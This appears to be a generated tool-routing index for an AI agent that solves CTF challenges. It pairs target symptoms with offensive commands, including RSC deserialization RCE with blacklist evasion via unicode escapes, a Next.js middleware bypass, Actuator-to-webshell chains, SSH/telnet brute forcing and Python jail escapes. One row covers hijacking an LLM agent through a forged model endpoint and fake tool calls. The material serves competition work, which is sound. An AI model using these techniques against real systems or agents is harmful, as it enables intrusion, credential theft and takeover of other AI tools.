# CAPABILITIES —— 按「看到的形状」检索的工具路由表

> 由 `backend/ctfagent/agents/capability_index.py` 生成，请勿手改。
> 触发词是**响应特征**，不是题名/题号：同一形状跨题复用。

共 199 条路由（工具文件均已校验存在）。

| 看到的形状 | 命令 | 为什么/判据 |
|---|---|---|
| JSON-RPC 回 `anvil/v1.x` / `hardhat` / `Geth`，或题目只论 isSolved()/合约余额 | `python3 {T}/tools/evmrpc.py probe --rpc <rpc>` | 调试节点=管理员权限：anvil_setBalance 清零判定余额即可，不必逆业务逻辑 |
| 校验用 64 位、结算/装配落 32 位；数量放大后金额变 0/负数/极小 | `python3 {T}/tools/wrapcalc.py plan --unit-price <price> --threshold <n>` | 回绕是静默取模不是报错；先算 q 让总和 mod 2^32 落到目标区间 |
| 登录/注册前先给 challenge，要求 sha256 前缀 0 个数 / hashcash | `python3 {T}/tools/pow.py solve --challenge-url <url> --post 'nonce=<n>'` | 难点是拼接顺序/进制/难度语义，不是算力 |
| 同一 nonce/token/券可并发复用；余额入账与去重是两步 | `python3 {T}/tools/webprobe/race.py run --url <url> --n 32` | 竞态窗口在「校验」与「入账」之间，单发永远测不出 |
| 页面是 SPA/JS 渲染，curl 只拿到骨架；或前端算签名/校验码 | `python3 {T}/tools/render.py <url> --json` | 先渲染再 --eval document.cookie；要登录用 --form + --click |
| 附件是加密 zip，且有已知明文（说明.txt/PNG 头/已知内容） | `bash {T}/tools/zipcrack.sh <zip> <plain>` | ZipCrypto 明文攻击（bkcrack）：已知明文 ≥12 字节，偏移要对 |
| 附件是 APK/HAP，需要 Java 源码级分析 | `bash {T}/tools/apk-decompile.sh <apk>` | 优先 jadx，缺省 apktool；先看 assets/ 与 res/raw 里的硬编码 |
| 根路径 404/空，但 /actuator、/actuator/health、/manage 有响应 | `python3 {T}/tools/webprobe/actuator.py scan --url <url>` | Actuator 全开 → jolokia → Tomcat MBean 挂 context + AccessLogValve 写 JSP，三步缺一不可 |
| Next.js App Router：页面有 _next/static / self.__next_f，POST / 带 Next-Action | `python3 {T}/tools/webprobe/rsc.py discover --url <url>` | Flight 反序列化 $1:constructor:constructor 取 Function，_prefix 当函数体执行；discover 会同时挖页面内联 script（id 常写成 8 位短 hex 放在 fetch 头里） |
| rsc.py 打通了 RCE 但读 token/flag 时返回 request rejected（原始字节黑名单） | `python3 {T}/tools/webprobe/rsc.py exec --url <url> --action <values> --cmd 'id' --unicode-escape` | 服务端按原始字节查 DENY：_prefix 整段转 \uXXXX 后不含敏感子串，JSON 解码后仍是完整 JS |
| 拿到命令执行但容器内没有 curl/wget | `python3 {T}/tools/webprobe/rsc.py exec --url <url> --action <values> --cmd 'node -e ...' --unicode-escape` | Node 容器可直接 require('http') 发请求；用 String.fromCharCode 拼 URL/头名可再绕一层字符串黑名单 |
| 有前置网关：同路径直连 403，改一个分隔符就 200；或 Host 只给登录页 | `python3 {T}/tools/webprobe/routebypass.py path --url <url> --public <ok-path>` | 403/404 是两套解析器（网关按 / 分段，后端把 %5c/%2f/..;/ 归一化） |
| 框架中间件是唯一鉴权门；想让框架以为它已经跑过 | `python3 {T}/tools/webprobe/routebypass.py path --url <url> --public <ok-path>` | Next.js CVE-2025-29927：x-middleware-subrequest 需重复 5 段才生效 |
| 允许提交模型 API 地址（base_url/api_base/model_url），服务端会来请求 | `python3 {T}/tools/templates/llm_agent_hijack.py serve --port 8001 --auto-recon` | 控制模型端点=控制 Agent 大脑；伪造 tool_use 把 MCP 工具变成自己的 RPC。--auto-recon 自动从根目录递归下探并读候选文件，不用手写 steps.json |
| 提交表达式但只回一个数字/行数/长度；或回显被净化 | `python3 {T}/tools/oracle_num.py calibrate --url <url>` | 1 if cond else 0 布尔化 + ord 二分，把数值通道变成逐字节通道 |
| 前端 dev server 可读 /src/*、有 sourcemap、页面引用 .tsx/.vue 源 | `python3 {T}/tools/webprobe/srcmap.py vite --url <url> --out src` | 未注册路由的私有组件常整份躺在 dev server 里 |
| 前端 bundle 里有 atob/混淆常量暴露另一套后端地址或路由 | `python3 {T}/tools/jseval.py sweep <js>` | 先还原真实后端再打；隐藏路由常只在 JS 里 |
| URL/表单里出现像 ID 的数字；401/403 与 200 空壳混在一起 | `python3 {T}/tools/webprobe/objid_fuzz.py probe --url '<url>' --known <id> --span 900` | 401/403=存在但不属于我（不是不存在）；200 空壳才是不存在 |
| 身份可能来自请求头（X-UserId 一类），但没有可观测差分 | `python3 {T}/tools/webprobe/header_identity.py probe --url <url>` | 同义头拼写（X-UserId/X-User-Id/X_Uid）本身就是一道坎 |
| 参数改了没反应，怀疑名字不对 | `python3 {T}/tools/webprobe/param_names.py probe --url <url> --base-name <field> --values <values>` | 双值差分判活：同名发两个值响应不同才算后端读了 |
| 401/403 但页面显然有内容 | `python3 {T}/tools/webprobe/method_matrix.py probe --url <url>` | 9 方法 × 覆盖头，只有 2xx + 正文差异才算绕过 |
| 隔一轮回来接力、入口行为突然不对（凭据全拒/banner 变/端口变），或怀疑打的是邻题机器 | `python3 {T}/tools/hostid.py check --host <url> --port 22 --value SHA256:<ssh-keygen -lf>` | 指纹变了就是另一个实例：旧 FINDINGS/「已满分」全按 stale，先重测入口；bind 一次留底 |
| 题面提到“历史版本接口/组件留在线上”，或同一功能有 v1/v2 痕迹；某版本 GET 404 | `python3 {T}/tools/webprobe/method_matrix.py versions --url <url> --path <ok-path> --versions v1,v2,v3` | 版本 × 方法分别差分：GET 404 不代表 PUT 404，只写不读的孤儿路由最可疑 |
| 准备把某个面写进台账当死路（actuator/备份/邮件枚举/字段猜名），或想说“这条路不通” | `python3 {T}/tools/webprobe/coverproof.py run --url <url> --items-file <src>/items.txt --label <field> --min-items 20` | 死路必须带覆盖面：少于阈值或有超时条目只算低置信；`check proof.json` 复核 |
| 登录/找回/注册前面有图形验证码（一次性、错一次换图） | `python3 {T}/tools/webprobe/authloop.py run --captcha-url <url> --login-url <url> --data '<json>'` | 取码→识别→提交→按“验证码错误”重来，成功落 token；每打一枪重跑一次 |
| 登录表单可用；或怀疑认证逻辑缺失/忽略密码 | `python3 {T}/tools/brute/login_bypass.py --url <url> --user admin` | 注释族/恒真族 × 通道重试 × 302/新Cookie/体diff 三态判命中 |
| JWT 出现；alg/kid/jku/x5u 可疑 | `python3 {T}/tools/cloudprobe/jwtkit.py decode <jwt>` | 报错驱动指纹：alg 白名单/路径约束逐项试探；jku 可控即自签注入 |
| register/资料更新接口接收 role/isAdmin 一类字段 | `python3 {T}/tools/webprobe/credmatrix.py scan --url <url>` | 批量赋值提权：注册即拿高权，不用打注入 |
| 模板可自定义（主题/签名/邮件模板/资料页预览） | `python3 {T}/tools/objgraph.py scan --engine <engine> --url '<url>'` | 先指纹后 payload；15 引擎矩阵见 skills/ctf-playbook/references/ssti-matrix.md |
| 用户输入进了 include/require/模板加载/文件读取参数 | `python3 {T}/tools/webprobe/include_probe.py probe --url <url> --param <field> --path /flag` | 读→远程包含→data→input 四通道按可达性排序 |
| 读文件参数 path=/file=/name= 且过滤是删掉 ../ 一类 | `python3 {T}/tools/bytepass.py solve --remove '../,./' --target '../'` | 过滤是 str_replace 删除时反解再生绕过；无解给绝对路径/编码变体 |
| PHP 有 unserialize/对象注入面，需要构造 POP 链 | `python3 {T}/tools/webprobe/phpgadget.py extract <src.html>` | 手写 serialize 长度/引号/NULL 必错，用 build 生成 |
| session 写入与读取 handler 不一致 / 序列化器可切换 | `python3 {T}/tools/webprobe/phpgadget.py build --spec '<json>'` | 写用 php、读用 php_serialize 一类不一致 → 对象注入 |
| 载荷要穿过日志/请求头/JSON 才执行；怕被通道转义改坏 | `python3 {T}/tools/escapechain.py run --payload <price> --channel <channel> --check php` | 先算落地字节再判能否编译，别直接写进日志 |
| 同一请求连发结果在漂移，或 N 个不同值给出同一指纹 | `python3 {T}/tools/selfpoison.py stuck --url '<url>' --values <values>` | stuck + 曾经不同 = 环境被我污染 → 先重开容器，别再调 payload |
| 同一请求有多种「长得一样」的结局，不知道 0 字节意味着什么 | `python3 {T}/tools/respforensics.py calibrate --url '<url>'` | 0 字节通常是「读了但执行失败」而不是「不存在」 |
| 写接口正常但找不到渲染点（二阶注入） | `python3 {T}/tools/webprobe/secondorder.py scan --seed <seed>` | 存储型要在另一个页面观测副作用 |
| 反射型回显；不确定净化器删了什么 | `python3 {T}/tools/webprobe/reflect_sink.py probe --url <url> --param <field>` | 被点名拦 / 载荷已执行但参数不对 / 整体消失，三种结论完全不同 |
| 表单是多步向导，走不通或跳回 | `python3 {T}/tools/webprobe/wizard.py walk --start <url> --probe '{7*7}' --expect 49` | 逐字段注入定位哪一步没进 sink |
| JSON 响应里有 parent_ref/expand*/children 一类引用 | `python3 {T}/tools/webprobe/refwalk.py walk --url <url>` | 沿引用爬到根节点，高权对象常挂在根上 |
| WAF 拦载荷，需要知道它到底拦哪些 token | `python3 {T}/tools/webprobe/waffp.py --url <url> --field <field> --context sqli` | 单 token 电池画像 + 7 编码通道矩阵 |
| 怀疑 SQLi 但只有布尔/时间通道 | `python3 {T}/tools/webprobe/sqlchain.py payloads --db <db>` | 回显→联合→报错→时间，按通道可达性排序再考虑逐位 |
| 对象存储/S3/MinIO/Azure/桶 出现；或拿到签名 URL | `python3 {T}/tools/cloudprobe/cloudprobe.py s3ls --url <url>` | 授权串只签 Host 不绑路径时，复用签名可跨前缀列举 |
| APK/DEX：需要还原 Java 逻辑，但环境没 jadx/androguard | `python3 {T}/tools/decomp.py --selftest` | 自写 dex 解析 + dalvik 反汇编，约 6 次调用可定位 FlagManager 语义 |
| 二进制里密钥/口令是运行时拼的或轻混淆藏密 | `python3 {T}/tools/binsecrets/binsecrets.py xor <bin>` | strings → 全 256 键单字节 XOR → 算法常量指纹 → 关键词邻近 |
| 客户端包里有高熵密文 + Base64/证书/常量 | `python3 {T}/tools/keyforge.py apk <apk> --prefix 'flag{'` | 素材组合搜索（证书只取单张 DER） |
| .so 有 ChaCha/AES 常量 + 二进制帧；或需要复现原生协议 | `python3 {T}/tools/nativeproto.py scan <so>` | response HMAC 可自证；先 scan 再 replay --auto-role |
| Android 环境检测（root/emulator/frida/magisk）挡在前面 | `python3 {T}/tools/triage.py <bin>` | 先判检测点在哪：Java 层 hook 还是 native 层 riskMask |
| macOS 可执行/Mach-O；Windows PE/.NET | `python3 {T}/tools/macwin.py analyze <bin>` | 平台专有格式解析后再谈算法 |
| Go 二进制剥符号，需要函数名↔地址 | `python3 {T}/tools/gore.py <bin> list` | Go1.18+ 精确；剥符号不等于没函数名 |
| 服务可反复问，但每次只回很少 bit（奇偶/长度/比较） | `python3 {T}/tools/oracle.py plan --kind rsa_parity --nbits 1024` | 先算预算三问（每次多少 bit / 共需多少 / 配额怎么计），hopeless 就换建模 |
| 大段查表/置换代码；密文只有一两组 | `python3 {T}/tools/ciphertable.py --selftest` | 黑盒变换先做可分离性检验，再谈仿射/统计 |
| 随机 S 盒 + 位置换 P 的 SPN，可任意加密 | `python3 {T}/tools/integral.py --selftest` | 先 probe() 判适用域再打积分 |
| 疑似校验与实现不一致（源码给了 but 行为不同） | `python3 {T}/tools/checkdiff.py <src>` | CD-01..CD-10 差异清单，比盲猜快一个数量级 |
| Python eval/exec 受限 shell、白名单 charset | `python3 {T}/tools/jailbreak/pyjail.py --popen 'cat /flag*'` | 双层 eval 第二行无过滤；f-string 可生成任意字符 |
| 自定义 Unpickler，find_class 只挡带点前缀 | `python3 {T}/tools/jailbreak/picklejail.py --probe-class builtins getattr` | GLOBAL(module,'__dict__') + SETITEM 注入别名再取属性 |
| 自定义 Unpickler 连 __setattr__/__getattribute__ 都换了、禁 REDUCE；保护代码自己用属性链拿内建（如 object.mgk.nested.__import__） | `cat {T}/playbooks/cards/CD-178-pickle-jail-mgk-chain.md` | 判据：读**保护函数的实现**而非黑名单——它靠哪条属性链拿内建，那条链就在 find_class 允许范围内；沿它逐段 GLOBAL 取中间对象，再用 BUILD/SETITEM/SETATTRS 达成等价调用（不需要 REDUCE） |
| 输入被限制到极小字符集（约 { } = ( ) " : * > + 空格），字母数字下划线全禁，eval/exec 求值、可能套两层 | `cat {T}/playbooks/cards/CD-179-fstring-narrow-charset.md` | 判据：确认 True/False 可用（{}=={}）且 f"{65:c}" 能出字符 → 图灵完备。布尔累加造数字、:c 造字符、相邻 f-string 自动拼接，不需要找漏网关键词 |
| 有 printf(buf) 且 buf 可控 | `python3 {T}/tools/fmtstr.py plan --target <off> --value <value>` | 栈上现成指针当 %n 目标；差低 16 位就单发 %hn |
| 准备手搓之前（G0 闸门，强制） | `python3 {T}/tools/route.py record --task <code> --observe '<shape>'` | 命中就必须先跑现成工具；rc=3 才允许手搓并记理由 |
| 同一假设连续失败 / 想知道该不该换题或买 hint | `python3 {T}/tools/budget.py status` | 按「无进展计数」而非计时；rc=3 止损，rc=4 该买 hint |
| 拿任何 flag/洞之前（验证闸门） | `python3 {T}/tools/gate.py verify <flag>` | 验证器不过不许提交；连续 2 次失败熔断 |
| 刚拿到一个新容器/新入口，深挖之前 | `python3 {T}/tools/webprobe/firstblood.py <url>` | 六件事一次跑完：响应头/Set-Cookie 里的 flag 形态、指纹、关键路径 catch-all、端口速扫 |
| 任一新响应到手；怀疑机密躺在响应头/响应体里 | `python3 {T}/tools/webprobe/leakscan.py --url <url>` | 请求侧 WAF 不管响应侧；flag 可能在 Set-Cookie: session_token=flag%7B...%7D |
| 前端有 JS bundle，想找隐藏接口/子域 | `python3 {T}/tools/JSFinder/JSFinder.py -u <url> -ou js_urls.txt -os js_subs.txt` | 反射收集 JS 里的 URL/子域，再逐个拉取看硬编码密钥与内部路由 |
| 401/403 且路径确定存在 | `bash {T}/tools/bypass-403/bypass-403.sh <url> <ok-path>` | 路径级 401/403 先跑这个；只有 2xx + 正文差异才算绕过 |
| 任意一组 payload 要对比响应差异（禁止手搓 curl 循环） | `python3 {T}/tools/webprobe/diffuzz.py --url '<url>' --payloads 'a;b;c'` | HTTP/TCP 双模式；按状态码/长度/时延桶/关键词自动聚类 |
| 自定义枚举（SSRF 内层、带登录态 API、参数名） | `python3 {T}/tools/webprobe/fuzz.py --base <url> --paths /debug,/status,/flag` | 判据是响应分桶而非「非 404」：404 桶里的长度/字段异常也会被拎出来 |
| 要发参数化 Web 请求，怕 shell 引号地狱 | `python3 {T}/tools/webprobe/probe.py --url <url>` | 所有参数经 argparse，绝不经 shell 二次解释；输出统一结构 |
| 登录成功后的第一个动作（不是挖隐藏端点） | `python3 {T}/tools/webprobe/paramtriage.py --url <url> --cookie <values>` | 提取页面/表单全部参数面 → 语义分诊 → 逐类小电池；文件名型参数是穿越高发 |
| 页面主题词明显，目录爆破撞出 403 目录 | `python3 {T}/tools/webprobe/themename.py --url <url> --probe` | 把主题词翻成英文缩写再打 403 目录；别只试 data.db/app.db 这类通用名 |
| 拿到命令注入点，需要摸连接符与字符过滤 | `python3 {T}/tools/webprobe/cmdprobe.py --url <url> --field <field> --base 127.0.0.1` | 连接符探测 → 字符过滤画像 → 绕过生成 → 执行，一条命令 |
| 命令注入点已确认，要反复取输出（引号/黑名单/<pre>） | `python3 {T}/tools/webprobe/cmdrelay.py run --url <url> --cmd 'id'` | ping 消音前缀 + <pre> 抓取 + 黑名单安全传输 + 内网拓扑侦察 |
| 上传/模板/注入点报「安全策略违规」并回显违规详情 | `python3 {T}/tools/webprobe/blacklist.py --url <url> --field <field>` | 一组标准 payload 并发探测，一条命令产出完整黑名单画像 |
| 上传点校验主格式、要求夹带次级格式（图片马） | `python3 {T}/tools/webprobe/polyglot.py --help` | 各容器对垃圾数据的容忍度：GIF/PNG 尾随容忍、ZIP 前置容忍、PDF 1KB 内可寻 %PDF- |
| 提交代码/payload 给打分型检测器（WAF/YARA/启发式） | `python3 {T}/tools/webprobe/oracleprobe.py --url <url>` | sweep 单词全扫出地板词 → combos 两两组合找「严格下降」；压制词常不是指示词 |
| 时间盲注全在 0.03s 返回，或反序列化任意 cookie 都放行 | `python3 {T}/tools/webprobe/sinkpreflight.py timing --url <url>` | 先判「没漏洞」还是「依赖没起来」：差异 < 0.5×预期 = NO_DB，别再换函数 |
| 要证明 SSRF/盲注/RCE 真的打通（带外回调） | `python3 {T}/tools/oob/listen.py --port 8888` | 记录每个请求的 IP/方法/路径/请求体，响应恒 200 ok |
| 只拿到部分旗（k<n）就要收工/交接，下一面旗的入口还没写清 | `交接里补 `remaining_entry` + `remaining_judgement` 两行（`write_handoff` 会跑 partial_close_warning 检查）` | k<n 收口必须写明下一面旗从哪个入口拿、手里已有哪条判据；只写「未拿到第二面」不算 |
| 同一个 IP 上结论突然全失效 / 怀疑靶场换装或换实例 | `python3 {T}/tools/hostid.py rotation --host 10.0.0.5 --port 80` | 按 title/Server/X-Powered-By 出换装表；跨键同名同指纹标「中转/共用靶面」；observe 记账、changed=旧结论作废；`brief_line()` 已进监督简报、`stale_warning()` 已进收工门 |
| 换了一场题/一轮跑完，想知道这次比上次快还是慢、钱花在哪 | `python3 {T}/tools/runmetrics.py --dir <self-log> --json /tmp/run.json` | 同一把尺子量每场：out tok / 重复调用 / 0 动作会话 / 静默尾巴 / 闸门触发；下一场加 --baseline /tmp/run.json 逐项判好或坏 |
| 同一条命令反复被墙钟砍断（长扫描/大字典），每回合都在原样重放 | `工作区 cut_streaks.json 自动记；第 2 次起提示切成 ≤15s 采样，第 3 次禁止再跑` | 跑通即清账；改参数算另一条命令；`tail_resume.cut_mid_action` 负责第 1 次那句话 |
| 中继/预览把响应截在 4096，台账写成「取不到/不可复原」 | `python3 {T}/tools/relayclip.py --file FINDINGS.md` | 截断 ≠ 不可达：rc=4 表示「截断+判死」同时出现；先试文本化/第二个代理/Range |
| 台账/交接里写了「9000/6379 形态符合…」但拿不出协议级证据 | `python3 {T}/tools/portform.py --file FINDINGS.md` | open 不是结论：rc=4 表示还有「开了但没判」的端口；先跑形态基线再写死路 |
| 端口扫出 9000 等非 Web 端口，直连像 php-fpm | `python3 {T}/tools/webprobe/fastcgi.py baseline <rpc>` | 禁止从零手搓 FastCGI 协议；baseline→fuzz→bypass→attr→rce 全套 |
| 有 HTTP 表单登录面且已确认凭据泄露 | `python3 {T}/tools/brute/http_brute.py --url <url> --users admin,devops,player --mirror --proof proof.json` | 镜像对 + 同名变体 + 小表；`--proof` 落送达率，交 `coverproof.py check` 才算打完 |
| 有 SSH 面且已出现用户名/口令泄露；或题面说“弱口令白给” | `python3 {T}/tools/brute/ssh_brute.py -H <url> --mirror --proof proof.json` | 默认账号序 player→user→ops-view→root；网络错误回队；送达率 <95% 只能写 [LOW-CONF] |
| 有 telnet 面（23）且已出现泄露 | `python3 {T}/tools/brute/telnet_brute.py -H <url> --mirror` | 单用户小表；禁止 unix_users × unix_passwords |
| 认出产品/组件，需要它的默认口令 | `python3 {T}/tools/wordlists/lookup_device_defaults.py <field>` | 按完整影响产品精确匹配；不以 # 开头的行就是口令（最多 20） |
| 回调/开放接口带 sign/signature/authorization，服务端对称校验 | `python3 {T}/tools/sigaudit.py mac --params <values> --sign <values>` | 审计「密钥是否来自手头材料」并离线复算；顺带测作用域复用 |
| RSA 解密接口只回奇偶性（或等价奇偶量） | `python3 {T}/tools/rsaoracle.py --selftest` | LSB/奇偶预言机通用二分恢复；明文远小于 n 时最有效 |
| 值域粗粒度预言机：只回「读了多少条 / 大于小于」 | `python3 {T}/tools/coarsebisect.py plan --nbits 1024` | 先用乘子让 m·f < n 求可比性再二分；K 要同时满足无回绕与分割点分辨率 |
| 可反复问同一秘密，但需先算信息率再决定打不打 | `python3 {T}/tools/infotheory.py --selftest` | CRC/nonce/LCG 类带噪预言机：不可行时 rc=3 立刻换建模 |
| 带噪回显（每次 k 个候选仅 1 真），允许自选模数/多项式 | `python3 {T}/tools/polygf2.py demo --bits 512` | GF(2) 多项式环 + 带噪 CRT；先算需要多少样本再采样 |
| 噪信道关系已知，要决定采样数与后端 | `python3 {T}/tools/relations.py --selftest` | 把「关系挖掘」与「后端求解」分开，参数变了不用重写 |
| 隐藏数问题（HNP）：模 n 已知、小未知数、r_i·m mod n 有上界 | `python3 {T}/tools/cryptolab/hnp_lattice.py --selftest` | 纯格求解不需 Sage；ECDSA nonce / 部分私钥 / 截断 LCG 都能套 |
| 非交换群上的 DH（对称群/矩阵群） | `python3 {T}/tools/dlp.py --help` | Pohlig–Hellman + BSGS：阶为光滑数时逐个素数幂 + CRT |
| CSIDH 型群作用 / 小密钥空间恢复 | `python3 {T}/tools/cryptolab/csidh.py --help` | 纯 python F_{p^2} 算术与 Vélu 构造式同源，不依赖 Sage |
| GF(2)[x] 多项式运算（CRC/线性反馈/带噪 oracle） | `python3 {T}/tools/cryptolab/gf2poly.py --selftest` | 别手写第三遍；纯 Python 位串表示，全解秒级 |
| MT19937 随机数可观测 | `python3 {T}/tools/cryptolab/mt.py --selftest` | untemper/twist/predict 全实现；624 个连续输出即可预测 |
| 黑盒分组密码/变换，先测结构再谈攻击 | `python3 {T}/tools/cryptolab/cipherlab.py analyze --samples <values>` | 分离性 → 非仿射 → GF(2^8) 数乘掩码一次跑完 |
| 能反复问 E:16B→16B，输入由服务端给（nonce||counter） | `python3 {T}/tools/cryptolab/septable.py probe --pairs <values>` | 线性尾部黑盒分组密码：逐字节查表恢复，不需恢复密钥 |
| 自定义 AES/SPN 变体，出现定常掩码 | `python3 {T}/tools/cryptolab/spnkit.py triage --hex <values>` | 定常掩码 = GF(2^8) 数乘 × AES MixColumns；E=L(F(x)) 一条多块查询即可证 |
| SPN 类密码要选攻击路线（差分/积分/线性） | `python3 {T}/tools/cryptolab/spn_probe.py --chall <values>` | 用题目自己的 encrypt + 自选随机密钥本地实测真值，零重实现风险 |
| spn_probe 判定 integral 之后 | `python3 {T}/tools/cryptolab/spn_break.py --chall <values>` | 先彩排（自选密钥本地生成 Λ-set）再打远程 |
| 拿到 chall.py / 源码形式的密码题 | `python3 {T}/tools/spec.py <src>` | 抽 CryptoSpec → 可执行模型 → 用结构不变量对齐约定 |
| 需要 import 题目给的 chall.py 做本地模型 | `python3 {T}/tools/cryptolab/challload.py <src>` | 安全加载（要求 __main__ 守卫），cryptolab 各工具共用 |
| 要连 CTF 服务行协议（banner 分片/延迟） | `python3 {T}/tools/cryptolab/netclient.py --help` | 单一持久缓冲，until() 只取匹配前缀绝不丢 rest——避免空读假失败 |
| 远程交互要稳健 read-until，或 pipe/pty 不确定 | `python3 {T}/tools/transport.py --help` | read-until 稳健接收 + pipe→pty 自动探测 |
| 要判定「是我的网还是靶机挂了」 | `python3 {T}/tools/conncheck.py <url>` | 出网/内网可达性三态判定；先分清本机断网 / 靶机挂 / 走错代理 |
| PIE 二进制启动打印 `leaked: 0x...` | `python3 {T}/tools/binleak.py base --leak <values> --offset <off>` | 已知泄漏立刻换算基址，并做 payload 可打性体检 |
| 二进制黑盒：能喂输入看输出，但逻辑读不动 | `python3 {T}/tools/binmodel.py <bin>` | 把二进制包成可探测预言机 → 压成模型 → 求解 → 再对拍 |
| 反汇编几千行读不完，需要事件级摘要 | `python3 {T}/tools/disasm.py <bin>` | 把逐行人读汇编压成四类事件表 |
| 沙箱没有 gdb/strace，需要 ptrace 级调试 | `python3 {T}/tools/dbg.py sys ./<bin>` | ptrace 极简调试器：syscall 追踪/崩溃分类/peek/单步 |
| 没有符号的 .NET(PE/CLI) 程序集 | `python3 {T}/tools/dotnetmeta.py <bin>` | 元数据 + IL 反汇编；字符串只能捞名字，真逻辑在 IL 里 |
| Go 二进制剥符号 | `python3 {T}/tools/binsecrets/gopclntab.py <bin>` | 剥符号 Go 的函数名→运行时地址表，可直接喂 gdb |
| 需要给 ELF64 打补丁改逻辑 | `python3 {T}/tools/patch.py <bin>` | 偏移/字面量强制分离 + 插入后自检；别手搓 bytearray 切片 |
| ROP：需要 gadget 扫描与链构造 | `python3 {T}/tools/rop.py scan <bin>` | 只扫可执行段；gadget/GOT 偏移与字面量强制分离 |
| 要观测运行中进程的内存/状态 | `python3 {T}/tools/obs.py --help` | ProcLens：/proc/pid/mem 读、PIE 基址自动换算、stride 扫描命中交错 |
| 密钥是残缺或结构损坏的 blob（DER 头被截/抹了几段） | `python3 {T}/tools/keyblob.py --help` | 自洽性扫描 + 顺序无关分量自证，先修结构再谈算法 |
| 有一串不明字节，怀疑是配对/置换结构 | `python3 {T}/tools/blobfit.py --help` | 结构化假设生成 + 打分（配对假设常显著高于次名） |
| 拿到密文表/常量表，想枚举变换组合 | `python3 {T}/tools/binsecrets/cipher_sweep.py --ct <values> --pad <values>` | xor/add/sub/rsub × 旋转 × 常数 × 双表 × 计数器全参数一次扫 |
| 校验不限字符集，但只有 32 位哈希值（FNV-1a-32 一类） | `python3 {T}/tools/binsecrets/fnv32_mitm.py --target <values>` | 中间相遇 + 分块防 OOM，求选择原像 |
| 小函数疑似等价于某个已知运算（popcount/线性组） | `python3 {T}/tools/equiv.py --help` | 12 候选 + 有限差分逐点验证；命中即转线性组，比硬逆快一个数量级 |
| 要扫 flag 候选（多层编码/JS unescape/反转 base64） | `python3 {T}/tools/flagscan.py <bin>` | 抽候选 + 验证收成一个入口 |
| java 依赖需要反编译 | `bash {T}/tools/java_dep_decompile.sh <bin>` | 无 jadx 时的 java 依赖反编译路径 |
| 开题想知道这是哪一族题 | `python3 {T}/tools/fingerprint.py <src>` | 开题指纹 → 攻击家族雷达；权重≥20 的项必须逐条写采纳/排除理由 |
| 识别出产品/版本，动手搜 web 之前 | `python3 {T}/tools/kbfind.py <values>` | 先查本地知识库：references/pocs 里常有同产品案例与现成 PoC |
| 附件是 pcap/pcapng | `python3 {T}/tools/pcap_extract.py <bin>` | pcapng(EPB) 与经典 pcap 通吃；Ethernet/VLAN/IPv4/TCP 提流与凭据 |
| 参数熵可疑：客户端可控的安全参数退化到极小集合 | `python3 {T}/tools/entropy.py --help` | 参数熵审计 + 可验证暴破壳；「密钥空间其实很小」常是最短路径 |
| flag 可能藏在多层编码里（图片/流量/JS） | `python3 {T}/tools/fpabs.py --help` | 数值题辅助：ULP 吸收边界分析（余额/账本类逻辑题） |
| 盲 pyjail：只有一个「输入表达式→回显」黑盒 | `python3 {T}/tools/jailmodel.py --probe` | 盲态必须先探再造再验：语义反推 → 载荷合成 → 验证出口 |
| pyjail 要先画能力地图再选逃逸链 | `python3 {T}/tools/jailbreak/jailprobe.py --help` | 系统探测替代逐条手试；关键原语黑盒完全可摸 |
| jail 白名单只允许少量字符，要构造任意整数/字符串 | `python3 {T}/tools/fstringgen.py gen --whitelist <values>` | f-string 字符生成编译器；walrus 生成任意 ord |
| 游戏题逻辑已白盒，但「符号→动作」编码靠猜 | `python3 {T}/tools/search.py --selftest` | 模型→搜索编译 + 编码反推；编码未知也能解 |
| 开局登记题目类别与分值（journal 飞轮） | `python3 {T}/tools/journal.py start <code> --cat web --pts <n>` | 结构化做题日志 + 缺失知识沉淀；每题 retro 是下一题的原料 |
| 一个假设已被否证过一次，要防死磕 | `python3 {T}/tools/thrash.py log --task <code> --hypothesis <shape>` | 同族连续 2 次失败报 BLOCK 立即换族；定性结论不算证据 |
| 有长采样/爆破要后台跑，前台不能占死 | `python3 {T}/tools/scheduler.py --help` | 三线并行 + 后台作业 + 断点续跑 |
| 开了多题并行，要决定下一小时投在哪 | `python3 {T}/tools/board.py --selftest` | 分值 × 时间 × 熔断合流成一条「接下来做哪题」的决策 |
| 想复盘本局量化画像（分数区间耗时/停滞耗时/通关损失/浪费率） | `python3 {T}/tools/metrics.py <values>` | 事件 CSV → 战役量化画像 + 自动诊断；复盘先看这个 |
| 新环境第一件事（缺件、词表、依赖） | `bash {T}/tools/preflight.sh` | 环境缺件清单（PEP 668 感知；无 root 时给精确安装命令） |
| 全量工具自检（修完工具/收工前） | `bash {T}/tools/selftest_all.sh --fast` | 开局快检跳过 7 个慢工具（~2min/100 工具） |
| v2 能力层要验收（合成实例 + 随机化泛化扫描） | `python3 {T}/tools/accept_v2.py` | 逐个引擎跑自测（子进程计时），防止「只写了没做」 |
| VPN/tun0 掉了，靶场突然全不可达 | `bash {T}/tools/vpn_up.sh` | tun0 探活 + 重连 + 90s 轮询；沙箱重置后必跑 |
| 要一次性看平台进度/容器地址 | `bash {T}/tools/tsecbench_status.sh` | 跑分一键状态：VPN/进度/is_completed/容器地址 |
| 要提交 flag（防 close 早于 submit） | `bash {T}/tools/tsecbench_submit.sh <code> <flag>` | submit 校验 correct:true 才 close + 进度复核 |
| 需要平台 API 而不是 shell 脚本 | `python3 {T}/tools/tsecbench.py --help` | 平台接入 python 入口（状态/提交/实例） |
| 要跑回归确认工具没被改坏 | `python3 {T}/tools/regress.py` | regress_manifest.json 驱动的回归矩阵 |
| 需要可复制的三段式 exploit 模板（oracle→本地→远端） | `python3 {T}/tools/templates/exploit_three_stage.py --help` | 三段式模板：oracle 建模 / 本地端到端 / 远端实弹 |
| 要生成 EL 注入载荷（Java） | `python3 {T}/tools/templates/el_inject_gen.py --help` | buildConstraintViolationWithTemplate 一类 EL 注入的载荷生成 |
| 要伪造 webcrypto 证明串 | `python3 {T}/tools/templates/webcrypto_proof.py --help` | 浏览器侧 crypto.subtle 校验的离线复现模板 |
| 需要在服务端进程里复现/劫持子进程行为 | `python3 {T}/tools/templates/procplay.py --help` | 进程级复现模板（伪造 PID/环境/argv） |
| 粗粒度预言机要接自定义适配器 | `python3 {T}/tools/templates/coarse_adapter.py --help` | 把题目自己的查询函数接进 coarsebisect |
| 线性尾部密码要接自定义样本源 | `python3 {T}/tools/templates/septable_adapter.py --help` | 把题目自己的查询接口接进 septable |
| 交互式 Web 探测阶梯（注入载荷被原样回显但没渲染） | `python3 {T}/tools/webprobe.py --help` | 带渲染判据 + 重试；把「吞包」与「注入失败」区分开 |
